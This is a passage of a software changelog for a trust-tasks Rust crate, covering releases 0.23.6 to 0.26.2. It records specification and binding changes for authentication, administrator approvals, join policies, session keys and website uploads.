- **vtc**: Administrator action list, approver-device step-up, and role-based authority ([#714](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/714))

* feat(vtc): administrator action list, approver-device step-up, and role-based authority

  Wire shapes for role-based administration at a community, the N-of-M
  approval action list, and an approver device as a re-authentication factor.
  Requirements: trustoverip/dtgwg-vti-spec#51 (VTI-APV-016 - 021,
  VTI-ACL-035 - 037, VTI-VTC-022 - 023). Design:
  OpenVTC/verifiable-trust-infrastructure docs/05-design-notes/
  vtc-{action-list,approver-step-up,admin-roles}.md.

  Action list (new family vtc/admin/actions):
  - _shared/0.1 Action (category approval|acknowledge|queue, status, threshold,
    approvals, summary rendered from the digested payload via JSON Pointers,
    templateDigest, per-approver challenge).
  - list/0.1 (views waitingForMe|requestedByMe|history|all, counts for the
    console badge), show/0.1, cancel/0.1, acknowledge/0.1.
  - A parked operation is answered with the existing trust-task-next-step/0.1
    (continuation proceed, expects vtc/admin/actions/show/0.1).
  - task-consent/decision/0.2: optional evidence (webauthn | approverSigned)
    and actionId; the document proof stays the approver's own.

  Approver step-up (new family auth/step-up/approver):
  - attest/0.1, the approver's signed statement (purpose stepUp|decision|enrol),
    carried embedded.
  - invite/0.1, redeem/start/0.1, redeem/finish/0.1, enroll/0.1 (self-service
    from an existing factor, subject's own signature), list/0.1, revoke/0.1,
    _shared/0.1 Approver.
  - auth/step-up/approve-request/0.4 (accepts, approvers) and
    approve-response/0.6 (approverSigned evidence).
  - vtc/install/claim/{start,finish}/0.3: claim under an existing DID with an
    approver instead of a passkey.

  Roles and capabilities:
  - acl/_shared/0.2 AclEntry with explicit act, keys and capabilities
    (VTI-ACL-006 - 008, -020), optional approve and approveCapabilities,
    resource-qualified capability grants (VTI-ACL-035), delegatedBy.
  - acl/{grant,update,show,list,revoke,change-role}/0.2 on AclEntry 0.2.
  - New family vtc/roles: _shared/0.1 RoleDefinition (a role is a ceiling),
    define/0.1, list/0.1, show/0.1, delete/0.1.

  All four bindings regenerated (Rust, TS, Go, Dart); check-bindings agrees.



## [0.26.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.26.1...trust-tasks-rs-v0.26.2) — 2026-10-02


### Added

- **auth/signing-key**: Enroll 0.2 — the identity's own authorization, and key replacement ([#712](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/712))

auth/signing-key/enroll/0.2 adds two optional members to 0.1:

  - authorization: a complete auth/signing-key/authorize/0.1 document (new),
    issued and signed by identityDid, addressed to the consumer, whose payload
    is the enrolment's payload with authorization removed. A valid one is the
    authority evidence of control over identityDid in place of an
    operation-bound step-up. For a holder who signs in with a key its agent
    holds (a VTA wallet persona) and has no passkey at the consumer, it is the
    only evidence available, and it is the stronger of the two.
  - replaces: an active delegation of the same identity revoked in the same
    critical section as the enrolment. At the consumer's cap a holder whose
    other keys live on browsers it no longer has could neither list nor revoke
    them — both need a working key — and so could not enrol at all.

  tooManyKeys gains details.activeKeys, listed only once the enrolment's
  authority evidence has been accepted. New codes: authorizationInvalid,
  replaceNotFound (one answer for every reason). The cap is decided after the
  evidence and standing, counting a replaced key as gone. Producers SHOULD mint
  a new key per enrolment: an expired delegation still answers
  alreadyEnrolled.

  authorization is an open object in the enroll schema on purpose: its proof
  covers every member, so a binding must not narrow it to a typed struct that
  drops one before verification.



## [0.26.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.26.0...trust-tasks-rs-v0.26.1) — 2026-10-02


### Added

- **vtc/join-requests**: A criterion states its admission, so any join policy is expressible (Keyring VTI-13) ([#710](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/710))

* feat(vtc/join-requests): a criterion states its admission, so any join policy is expressible (Keyring VTI-13)

  A community's join criteria could not express its join policy. A criterion
  was a DCQL query (presentation-definition) with optional vetting, so it could
  not say:
  - that nothing is required: DCQL asks for at least one credential, so an
    open community had to delete every criterion;
  - that a submission meeting it is reviewed rather than admitted;
  - that an invitation is required, outside `vetting`;
  - whose credentials count.
  And submit decided against an unseen "active join policy", so an applicant
  could not tell an automatic path from a queue.

  A criterion is now one way into the community: what it requires and how a
  submission meeting it is decided.
  - vtc/_shared/0.2 schema-registry: AcceptsCriterion gains `admission`
    (REQUIRED: automatic | review), `credentialIssuers` (community | recognised
    | any, with `query`) and `invitationRequired`. `query` becomes OPTIONAL.
  - vtc/schemas/accepts/register, show, list 0.2: adopt it.
    register/0.2 adds `unsupportedRequirement`.
  - vtc/join-requests/manifest/0.3: `admission`, `credentialIssuers` and
    `invitationRequired` on Criterion; `presentationDefinition` OPTIONAL;
    `requirementsDigest` REQUIRED on every criterion. Criteria are listed in the
    order the community decides by. An empty list means no applications are
    accepted.
  - vtc/join-requests/submit/0.3: `criterion` names the criterion by digest. A
    submission naming none is decided under the first criterion it meets.
    Deciding is stated normatively. Not meeting a criterion never admits;
    `review` refers and never admits by itself; `automatic` admits unless the
    community refuses or refers on recorded grounds outside its criteria.
    Nothing outside a criterion admits anyone. New codes `criterionUnknown` and
    `notAccepting`.

  The specifications state no default criterion and prefer none. Open
  admission, review only (where invitations and trusted credentials admit no
  one), invitation only, credential-gated, vetted, and any combination or set
  of alternatives are expressed the same way, and each community's
  administrators choose. Earlier versions are unchanged.

  Bindings regenerated (Rust, TS, Go, Dart).



### Specifications

- **vtc/join-requests/status**: An approved applicant can ask for its credentials again ([#709](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/709))

* spec(vtc/join-requests/status): an approved applicant can ask for its credentials again

  An approved join is not finished until the membership credential reaches the
  applicant, and nothing in the family could say it had not, or ask for it again.
  In the field a persona was approved, listed as a member, and stayed Pending in
  its client: the credential push was lost, and a poll answering `approved` sent
  nothing.

  status/0.1 (draft, in place):
  - request `resendCredentials`: ask for the already-issued credentials again.
  - response `credentialsDelivered` (on `approved`): whether the community holds
    the applicant's acknowledgement.
  - response `credentialResend` (`queued` | `notNeeded` | `rateLimited`) and
    `retryAfter`. Absent after the flag means the consumer does not support it.
  - A re-delivery MUST send what was issued and MUST NOT issue anew; it goes to
    the request's applicant only, and the consumer rate-limits it.
  - `sideEffects` moves from `none` to `mutating`, so the task declares
    `issuedAtRequirement: REQUIRED` and carries an `## Authorization` section:
    ownership of the request.

  All four bindings regenerated.



## [0.26.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.25.4...trust-tasks-rs-v0.26.0) — 2026-10-01


## [0.25.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.25.3...trust-tasks-rs-v0.25.4) — 2026-10-01


### Added

- **vta/webvh/dids/create**: 1.1 states `serverless` in the response ([#702](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/702))

* feat(vta/webvh/dids/create): 1.1 states `serverless` in the response

  A serverless DID exists only in the VTA until the caller serves its first log
  entry. In 1.0 the response says so only by leaving out `serverId`. A client
  that missed the absence went on to resolve a DID nobody serves, and failed later
  with an error naming the DID rather than the cause (Keyring VTI-20: a persona
  minted on a VTA with no hosting server registered got through whoami, contexts,
  mint and key borrow before failing).

  1.1's response REQUIRES `serverless`. It is true exactly when the request named
  no `serverId`, and then the response carries `logEntry` and no `serverId`. A
  producer reads it rather than inferring it. 1.1 is a new version rather than an
  edit to 1.0 because 1.0's response refuses unknown members; both stay draft
  (SPEC §5.2 permits the required member as a MINOR at draft). The request schema
  is unchanged.

  Bindings regenerated (Rust, TS, Go, Dart).



## [0.25.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.25.2...trust-tasks-rs-v0.25.3) — 2026-10-01


### Specifications

- **vtc/members**: Step-up passkey notice tells a member who enrolled or revoked one for them ([#700](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/700))

Models vtc/members/step-up-passkey-notice/0.1 on git-ns/right/break-glass-notice: a
  one-way, unsolicited notice with no reply. Covers auth/passkey/enroll/invite and
  auth/passkey/revoke/finish acting on a member's stepUp credential, naming the
  event, the credential id, who acted, and when, with an optional admin reason -
  so an administrator (or an attacker using that standing) enrolling or revoking a
  step-up passkey for a member is never silent.



## [0.25.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.25.1...trust-tasks-rs-v0.25.2) — 2026-10-01


### Specifications

- **vtc/endorsements**: Community identity checks are vetted/1 statements ([#697](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/697))

Reverse the reserved IdentityVerificationCredential design of #695. The
  registry's vetted/1 (trustoverip/dtgwg-vsc-registry#24) now admits the
  community itself as issuer, so a community records its own identity checks as
  a vetted/1 statement rather than minting a separate credential type. All
  affected specs are `draft` and change in place.



## [0.25.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.25.0...trust-tasks-rs-v0.25.1) — 2026-09-30


### Specifications

- **vtc/endorsements**: IDVC issuance and reserved type values, matching VTI ([#695](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/695))

Describe what the implementation (OpenVTC/verifiable-trust-infrastructure#1859)
  does. All affected specs are `draft` and change in place.



## [0.25.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.24.9...trust-tasks-rs-v0.25.0) — 2026-09-30


### Specifications

- Conform vetting, member and endorsement credentials to DTG VSC/VAC and the predicate registry ([#691](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/691))

* spec(vetting)!: conform vetting credentials to DTG VSC/VAC and the predicate registry

  The credentials the vetting family defines now follow the latest DTG
  Credentials Core Specification and the DTG VSC predicate registry. All
  affected specifications are `draft`, so they change in place (SPEC §5.2).

  Vetting Statement (vetting/session, vtc/vetting/revoke-statement): no longer
  an `EndorsementCredential`. It is a Verifiable Statement Credential —
  `type` [VerifiableCredential, DTGCredential, StatementCredential], `@context`
  [credentials/v2, https://registry.trustoverip.org/dtg/context/v1],
  `issuerScope` directed or public, `taskContext` and `taskDigestMultibase`
  both REQUIRED — with `credentialSubject.predicate`
  https://registry.trustoverip.org/dtg/vsc/vetted/1 and the vetting body in
  `credentialSubject.object.value`. The body's `type` member is gone; the
  predicate carries the meaning. The example's statement digest is recomputed.



## [0.24.9](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.24.8...trust-tasks-rs-v0.24.9) — 2026-09-30


### Added

- **specs**: Trust Tasks for the remaining VTA/VTC REST-only surfaces ([#692](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/692))

Three REST operations had no Trust Task spec: vta/metrics/show/0.1 (the
  VTA's Prometheus-shaped metrics, admin-only, reusing did-management's
  shared MetricsSnapshot shape), vta/attestation/mnemonic-status/0.1 (the
  super-admin check of the one-time mnemonic export window), and
  vtc/vetting/hidden/publish/0.1 (turning on, or rotating, hidden-vetter
  admission for a criterion).

  auth/sign-out, community/branding, community/requested-attributes,
  vetting/vetters (list), vetting/auto-grant and vetting/revocations
  already have specs matching their REST routes; no gap there.

  Regenerated Rust, TypeScript, Go and Dart bindings.



## [0.24.8](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.24.7...trust-tasks-rs-v0.24.8) — 2026-09-29


### Added

- **vtc**: Pairwise revoke authorization and admin-resend for vetters ([#689](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/689))

vtc-service kept two REST-only doors because no Trust Task spec expressed
  them: relationships/revoke's DELETE route accepts a VrcRevokeAuthorization
  proving control of a pairwise relationship DID, and vetting/vetters/resend
  kept an admin route for resending another member's grant.

  - vtc/relationships/revoke/0.2 adds an optional pop, a proof of possession
    by the relationship's issuerDid bound to this document and to the edge,
    mirroring vtc/relationships/publish/0.2's pop. 0.1 is unchanged and not
    retired.
  - vtc/vetting/vetters/resend/0.2 adds an optional memberDid so an
    administrator can resend a named member's live grant, requiring the
    community-administrator capability. 0.1 is unchanged and not retired.

  vtc/endorsements/{list,show,revoke} already exist and already match their
  REST routes; no gap there.

  Regenerated Rust, TypeScript, Go and Dart bindings.



## [0.24.7](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.24.6...trust-tasks-rs-v0.24.7) — 2026-09-29


### Added

- **git-ns**: Administrator reads as Trust Tasks ([#686](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/686))

* feat(git-ns): administrator reads as Trust Tasks

  Six VTC git-ns console REST reads had no Trust Task equivalent: the admin
  console's Repos plugin (rights, jobs, projection, accounts) and activity
  feed were served only over a bearer admin session, with no signed,
  transport-agnostic path.

  New specs:

  - git-ns/right/list/0.1 — the whole-community rights picture (recorded and
    v0.1 role-derived grants), each row's subjectMember/granterDeparted.
    A new spec rather than a git-ns/view revision: the role-derived rows are
    not RightRecords (no granter, no grant time) and the administrative
    membership facts are not member-facing, so folding them into view/0.5's
    shared RightRecord would widen every other consumer of that component.
  - git-ns/right/issued-by-departed/0.1 — recorded rights grouped by a
    departed granter, alongside the community's cascade_on_departure policy.
  - git-ns/bridge/job/list/0.1 — the bridge job queue, scoped to administered
    namespaces like git-ns/namespace/list and git-ns/repo/list.
  - git-ns/projection/show/0.1 — what is published to the Trust Registry,
    and how many records the next reconciliation pass will change.
  - git-ns/account/list/0.1 — every member's linked forge account,
    community-wide, since git-ns/view only returns the caller's own.
  - git-ns/activity/list/0.1 — rights changes, drift and bridge jobs
    interleaved into one timeline, scoped like the namespace/repo listings.

  All six declare proof REQUIRED, an Authorization section naming either the
  community-administrator capability (rights, issued-by-departed,
  projection, accounts — matching the REST handlers' SuperAdminAuth gate) or
  namespace-administrator standing (jobs, activity — matching the namespace
  and repo listings' pattern), and a cursor/limit paged list shape.
  git-ns/_shared/0.5 adds AdminRightRow and RightOrigin, the row shape right/list
  and right/issued-by-departed share.

  Regenerated all four bindings (Rust, TypeScript, Go, Dart).

- **auth**: Proxied authenticate and session-key refresh ([#687](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/687))

## Summary

  webvh#238 kept three REST auth routes because no Trust Task covered them: the VTA-proxied SIOPv2 login (`POST /api/auth/challenge` + `POST /api/auth/`) and the session-key-bound refresh (`POST /api/auth/refresh`). This PR closes both gaps so webvh can delete its last REST auth routes.

  - **`auth/authenticate/0.3`** — adds an optional proxied form. `payload.principal` names the VID being authenticated as when it differs from the document's `issuer`; `payload.delegationEvidence` carries whatever the auth service's own policy requires as evidence that `issuer` (the delegate, e.g. a holder's VTA) may act for `principal`. The resulting `Session.subject` is `principal`; the new `Session.actor` (shared `_shared/0.3` Session schema) records the delegate, so audit and revocation never conflate the two. The ordinary (self-authenticating) form from 0.2 is unchanged, including the `sessionKey` binding.
  - **`auth/refresh/0.2`** — accepts a `proof` made by the session key bound at login (`auth/authenticate/0.2`/`0.3`), required in addition to the refresh token whenever the located session carries one (`sessionKeyProofRequired` otherwise). Adds an absolute session lifetime rule: refresh MUST NOT advance `Session.expiresAt` past `Session.absoluteExpiresAt`, refusing with `sessionLifetimeExceeded` once reached — the session key is never accepted as approval/step-up authority, only as a binding check layered on the bearer token.

  Both specs add an `## Authorization` section (framework 0.6.0, required for consequential tasks), the four Security & Privacy sub-headings covering delegation abuse, stolen session keys and refresh-token theft with valid/invalid examples, and `## Changes from` sections.

  All four bindings (Rust, TypeScript, Go, Dart) regenerated and cross-checked.

  ## Test plan

  - [x] `npm run validate`
  - [x] `npm run check-bindings`
  - [x] `cargo test -p trust-tasks-rs -- specs::auth` (81 passed)
  - [x] `cargo test -p trust-tasks-rs --features validate -- specs::auth::authenticate::v0_3 specs::auth::refresh::v0_2` (8 passed, including `rejects_invalid_examples`)



## [0.24.6](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.24.5...trust-tasks-rs-v0.24.6) — 2026-09-28


### Added

- **vta/contexts/update-did**: 1.1 — clear a context's DID with did: null ([#684](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/684))

* feat(vta/contexts/update-did): 1.1 — clear a context's DID with did: null

  1.0 required a non-empty `did`, and `vta/contexts/update` only ever sets
  one, so once a context had a DID it could be replaced but never removed.
  The VTA refuses to delete a DID a context acts as and tells the operator
  to reassign it — which left no way to retire a context's last DID short
  of assigning one they did not want.

  1.1 makes `did` nullable: `null` leaves the context with no DID, the
  same state as one created without, and the record comes back with `did`
  absent. A string `did` must now match the DID Core §3.1 grammar; 1.0's
  `minLength: 1` accepted "did:" and "hello" as identities. Both are
  permitted as a MINOR bump on a draft spec (SPEC §5.2), and a 1.1
  consumer must still accept 1.0.



## [0.24.5](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.24.4...trust-tasks-rs-v0.24.5) — 2026-09-28


### Added

- **vtc/website**: Website content moves as a chunked Trust Task transfer ([#682](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/682))

Replaces the raw-byte REST routes (GET/PUT /website/files/{path}, POST /website/deploy) with Trust Tasks, modelled on backup/* and reusing vta/_shared/0.1/backup-transfer's chunk vocabulary:

  - vtc/website/upload/begin — commits the target (a file at a path, with optional ifMatch, or a whole-site bundle), total size, whole-content SHA-256 and every chunk digest before any byte moves.
  - vtc/website/upload/chunk — one chunk of up to 256 KiB, checked against the manifest on arrival; idempotent.
  - vtc/website/upload/commit — reassembles and verifies the SHA-256; writes a file target atomically, or stages a bundle.
  - vtc/website/upload/abort — discards an open or staged upload.
  - vtc/website/deploy — publishes a staged bundle (live replace, or a new managed generation with pruning).
  - vtc/website/files/show — ranged reads of up to 256 KiB with the whole-file etag.

  begin, chunk and files/show declare maxDocumentBytes (256 KiB, 352 KiB, 352 KiB response), so the community's 64 KiB default is not raised for every other task. Shared component vtc/_shared/0.1/website-transfer. Bindings regenerated for Rust, TypeScript, Go and Dart.

- **vtc**: Trust Tasks for the community's REST-only admin surfaces ([#680](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/680))

* feat(vtc): Trust Tasks for the community's REST-only admin surfaces

  Specifies, at 0.1, the VTC operations that existed only as REST routes, so each can be served as a sender-bound signed Trust Task over TSP, DIDComm or HTTPS:

  - auth/signing-key/{enroll,list,revoke} — delegated signing keys (the admin console's non-extractable browser key). Enrolment is signed by the key being enrolled (proof of possession) and names the identity it acts for; control of that identity is established by separate authority evidence, which the reference implementation takes as an operation-bound passkey step-up.
  - vtc/community/{branding,requested-attributes,join-discovery}/{show,update}
  - vtc/schemas/{register,list,show,delete} and vtc/schemas/accepts/{register,list,show,delete} — register and show declare maxDocumentBytes, since a credential schema exceeds the 64 KiB default.
  - vtc/vetting/vetters/grants/list, vtc/vetting/auto-grant/{show,update}, vtc/vetting/revocations/list
  - vtc/relationships/{suspend,restore} — the edge issuer's own proof replaces the REST pop authorization.
  - vtc/join-requests/vetting/show, and vtc/join-requests/query — its own task rather than credential-exchange/*, because an administrator instructs the verifier, which alone can author the query's challenge.
  - vtc/rooms/list — under vtc/, not rooms/, because it is authorized by host ACL and rooms invariant I5 forbids that for any rooms/* task.

  Shared components: auth/_shared/0.1/signing-key and vtc/_shared/0.1/{community-presentation,schema-registry,vetting-auto-grant,relationship-lifecycle}. Relationship persona attach/detach stays out, blocked on dtgwg-cred-spec#9. Bindings regenerated for Rust, TypeScript, Go and Dart.

- **spec-meta**: A specification declares its own maximum document size ([#679](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/679))

Adds an optional front-matter member, maxDocumentBytes { request?, response?, rationale }, stating the largest serialized Trust Task document (proof included, transport envelope excluded) of each variant that a consumer serving the task must not refuse on grounds of size alone, and should refuse beyond with malformedRequest.

  SPEC §12.4 already tells a consumer to bound what it parses at "a body-size limit appropriate to the Trust Task specification's payload", and §7.3 item 19 notes that a transport-layer limit is the wrong place to pick the number; until now no specification could say what it was. A consumer serving many tasks therefore applied one blanket cap sized for the small ones, and a task that legitimately carries a JSON Schema or a chunk of a file was refused. This lets the bound be stated, and enforced, per type.

  - specs/spec.meta.schema.json: the member (at least one variant, 1 KiB to 16 MiB; larger content belongs in a chunked transfer).
  - trust-tasks-codegen: reads it and emits Payload::MAX_DOCUMENT_BYTES on the request and response impls, plus schema_index::max_document_bytes_for(type_uri) for a dispatcher that learns the type before parsing. An absent variant never inherits the other's bound.
  - trust-tasks-rs: the trait constant, defaulting to None.
  - check-bindings: holds Rust's constants to the front matter, re-derived independently.
  - CONTRIBUTING-SPECS: when and how to declare it.

  Rust only for now, like ERROR_CODES; the TypeScript, Go and Dart generators do not emit it yet. The framework text (a §7.3 item) is proposed in the canonical specification repository; this is the registry's half.



### Specifications

- **webvh/witness/sign**: Let a witness sign the entry that deactivates a DID ([#681](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/681))


## [0.24.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.24.3...trust-tasks-rs-v0.24.4) — 2026-09-28


### Added

- **trust-task-discovery**: Publish 0.3, a responder advertises its acceptance window ([#677](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/677))

A consumer refuses a document whose issuedAt lies outside its acceptance
  window (SPEC §7.2 item 13), and the framework leaves that window to the
  consumer's policy. A producer that holds a document before delivering it
  (store-and-forward, retry, escalation, a queue replayed after a restart)
  cannot tell a document the consumer will still accept from one it will
  refuse as expired. So it cannot tell when to issue a new attempt (SPEC
  §8.4) instead. The only alternative is a constant both ends share.

  - specs/trust-task-discovery/0.3: the response gains an optional
    acceptanceWindow { maxAgeSeconds, clockSkewSeconds }, in whole seconds.
    It appears at the response level, and on an expanded supportedTypes
    entry, where the entry's value takes precedence.
    - Responder: MUST NOT state a window wider than it applies, and is not
      bound by what it advertised.
    - Discoverer: authenticated responses only. SHOULD NOT send after
      issuedAt + maxAge, and MUST NOT after issuedAt + maxAge + skew. It
      issues a new attempt instead (fresh id and issuedAt, same thread,
      new proof), and never re-stamps under the original id (idConflict).
      It does not issue a new attempt of a consequential task unless a
      repeat is harmless or recognizable. It never backdates to fit a
      window, bounds its new attempts, and treats a refusal as the answer.
    - Absent: the discoverer has learnt nothing. It falls back to the
      window the task's specification states (item 17) or its own, with
      the typical skew tolerance of at most 60 s. Absence is never read as
      "no window".
    - The response is closed, so a 0.2 discoverer that validates would
      reject the member. §5.2 makes an added optional member a MINOR
      increment, hence 0.3 rather than an edit to 0.2.
    - Response-side invalid examples: a missing member, a zero max age,
      negative skew, fractional or string values, an unknown member, and
      a malformed entry-level window.
  - trust-tasks-codegen: a payload.invalid-examples.json fixture may carry
    "variant": "response". It is checked against Response and its
    sub-schema by a separate rejects_invalid_response_examples test. It is
    refused in a spec with no response. Existing fixtures, and every other
    generated module, are unchanged.
  - CONTRIBUTING-SPECS.md documents the variant.
  - Bindings regenerated (Rust, TS, Go, Dart).

  The framework text (SPEC §10) still names 0.2 as the current version.
  That is a change to the canonical repository and follows separately.

  Proposed from OpenVTC/verifiable-trust-infrastructure#1799, where both
  ends currently share a constant window.



## [0.24.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.24.2...trust-tasks-rs-v0.24.3) — 2026-09-28


### Added

- **auth**: Authenticate 0.2 binds a session key to the session ([#675](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/675))

A wallet login signs the auth/challenge/auth/authenticate exchange with the
  subject's own key, which today means one wallet prompt per console call for
  the lifetime of the session -- there is no equivalent of the passkey login
  path's browser-bound key. This adds an optional payload.sessionKey (a
  did:key VID) to auth/authenticate: the producer generates it fresh per
  login, ideally as a non-extractable key, and the consumer binds it to the
  session it creates. Once bound, a proof by that key stands in for the
  subject for that session only -- bounded by the session's expiry and acr,
  and never accepted where a spec requires an assertionMethod attestation
  (auth/step-up/approve-response, task-consent/decision, confirm/response).
  Consumers that don't support the requested key type MAY refuse with the new
  auth/authenticate:sessionKeyUnsupported code.

  The shared Session shape gains the same optional sessionKey member, as a new
  _shared/0.2 component version (auth/whoami and auth/sessions/list still pin
  0.1 and would need their own version bump to surface it -- out of scope
  here). wireCompatibleWith was considered and not declared: 0.2 is a strict,
  non-identical superset of 0.1's wire shape, not the wire-identical case that
  field is for.

  Regenerated all four bindings (Rust, TS, Go, Dart) and confirmed
  check-bindings agrees across all of them.



## [0.24.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.24.1...trust-tasks-rs-v0.24.2) — 2026-09-27


### Added

- **vta/services**: Rollback 1.1 with a mediator drain window ([#670](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/670))

`vta/services/rollback/1.1` adds an optional `drainTtlSecs`, the member
  update 1.1 added in #656, with the same rules. A rollback of a mediated
  transport (`didcomm`, `tsp`) can move it off its current mediator, which then
  drains; 1.0 gave the operator no say in how long, so the agent could only apply
  its default. The VTA's CLI (`services didcomm rollback --drain-ttl`) and SDK
  carry an operator-chosen window that rollback 1.0 cannot express, so a rollback
  landing on a drain transition silently took the default.

  - Refused (`malformedRequest`) for `rest` and `webauthn`.
  - Absent takes the agent's default; a value below the floor may be raised to
    it, and must be over a request carried by the mediator being replaced.
  - One mediator carrying both mediated transports drains once, reported by a
    single `drainUntil`.
  - Accepted with no effect when the rollback leaves no mediator draining, since
    whether it drains depends on stored state the operator may not have in view.

  A 1.0 request is a valid 1.1 request; the response is unchanged (the shared
  `RollbackResult` already carries `drainingMediator` and `drainUntil`).

  Rust, TypeScript, Go and Dart bindings regenerated.



### Documentation

- **specs**: Operational examples sign for authentication ([#669](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/669))

VTI-KEY-022 ([#637](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/637)) moved a Trust Task document's proof default to
  proofPurpose: authentication, reserving assertionMethod for the closed
  list of attestations and approver decisions (auth/step-up/approve-response,
  task-consent/decision, confirm/response). #637's own sweep updated the
  top-level examples that existed at the time; this catches the git-ns
  minor versions published after that sweep, plus acl/swap-key,
  did-management/did/publish and SPEC.md's own examples, which still
  showed assertionMethod on an operational document's proof.

  Left unchanged: real attestations (task-consent/decision,
  auth/step-up/approve-response, confirm/response), embedded
  credentials and signed artefacts (vetting cards, witness proofs, the
  vault/credentials responses, the role credential in
  vtc/vetting/vetters/grant), DID-document verification-relationship
  references, the generic keys/derive-and-sign-document signing service,
  vault/sign-trust-task (PR #667 is open against it), and the
  provision/integration invalid-examples fixtures that already
  demonstrate this rule.

  Regenerated all four bindings; only Rust had a diff, since its codegen
  embeds each spec's fenced examples as conformance tests.



## [0.24.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.24.0...trust-tasks-rs-v0.24.1) — 2026-09-27


### Specifications

- **vault/sign-trust-task**: The proof purpose follows the document type ([#667](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/667))

* spec(vault/sign-trust-task): the proof purpose follows the document type

  An operational document is signed for authentication; assertionMethod only
  for types whose specification defines them as the issuer's attestation
  (approve-response, task-consent/decision, confirm/response). The maintainer
  decides it from type, never the consumer. Aligns 0.1 and 0.2 with the
  framework's proof-purpose rule.



## [0.24.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.23.6...trust-tasks-rs-v0.24.0) — 2026-09-27


### Fixed

- **codegen**: Generate usable types for oneOf branches that use not ([#665](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/665))

typify (0.6) merges a `oneOf` branch's own keywords into the untagged
  enum variant it synthesizes for that branch. A bare `not: {"required":
  ["x"]}` is a shape it handles directly — property `x` is simply absent
  from that variant. Wrap the same exclusion in `anyOf` (the shape a
  3-way mutual-exclusion group needs, e.g.
  auth/passkey/enroll/invite/update/0.1's role/expiresAt/extendBy) and
  typify's merge instead produces an uninhabited `pub enum
  PayloadVariant0 {}` for that branch, so a payload carrying only `role`
  (plus `inviteId`) could never deserialize — and silently drops a
  property required only by that branch from every *other* branch's
  variant too, so `role` + `expiresAt` together also failed to
  round-trip. auth/revoke-session/0.2 has the same three-way `not:
  {anyOf: [...]}` shape and produced the same uninhabited nested type,
  though there it never broke a valid document (no shared field to
  drop).

  Only conformance example exercised extendBy alone, which is why this
  was never caught. Added role-only, expiresAt-only and role+expiresAt
  examples to auth/passkey/enroll/invite/update/0.1's spec.md, one per
  oneOf branch plus their combination.

  Fixed with a new preprocessing pass in trust-tasks-codegen,
  desugar_oneof_with_compound_not, which drops a oneOf combinator from
  the copy of the schema handed to typify whenever any branch's not is
  more than a single {"required": ["x"]} guard. Re-expressing the oneOf
  as anyOf (at least one) plus a pairwise not (no two at once) -
  oneOf's own JSON Schema definition - was tried first and does not
  help: typify applies the identical broken merge to a not wrapping
  anyOf/allOf regardless of which combinator carries it. The wire
  schema (SCHEMA_JSON / ValidatedPayload::validate_value, and the
  TypeScript/Go/Dart bindings, generated independently of typify) is
  captured before this pass runs and is unaffected, so the actual
  mutual-exclusion constraint is still enforced at runtime; only the
  Rust type for the two affected specs becomes fully permissive, matching
  what the other three languages already generate for this schema. A
  plain discriminated oneOf (every branch's not, if any, a single
  {"required": ["x"]}) is untouched and still renders as a clean Rust
  enum.

  Scanned every schema under specs/ for a oneOf/anyOf branch using not.
  Only these two combine it with oneOf; the rest (auth/revoke-session/0.1,
  vta/app-state/put/1.0, vta/app-state/put-many/1.0,
  vtc/registry/sync-jobs/retry/0.1, credential-exchange/issue/0.1, and a
  few uses of not outside any oneOf) were unaffected and are unchanged
  after regenerating.

  Regenerated all four bindings; only the two affected Rust modules
  changed.



## [0.23.6](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.23.5...trust-tasks-rs-v0.23.6) — 2026-09-27


### Added

- **vta**: Trust Tasks for the VTA's REST-only health, restore-status, session-revocation and wrapping-key routes ([#663](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/663))

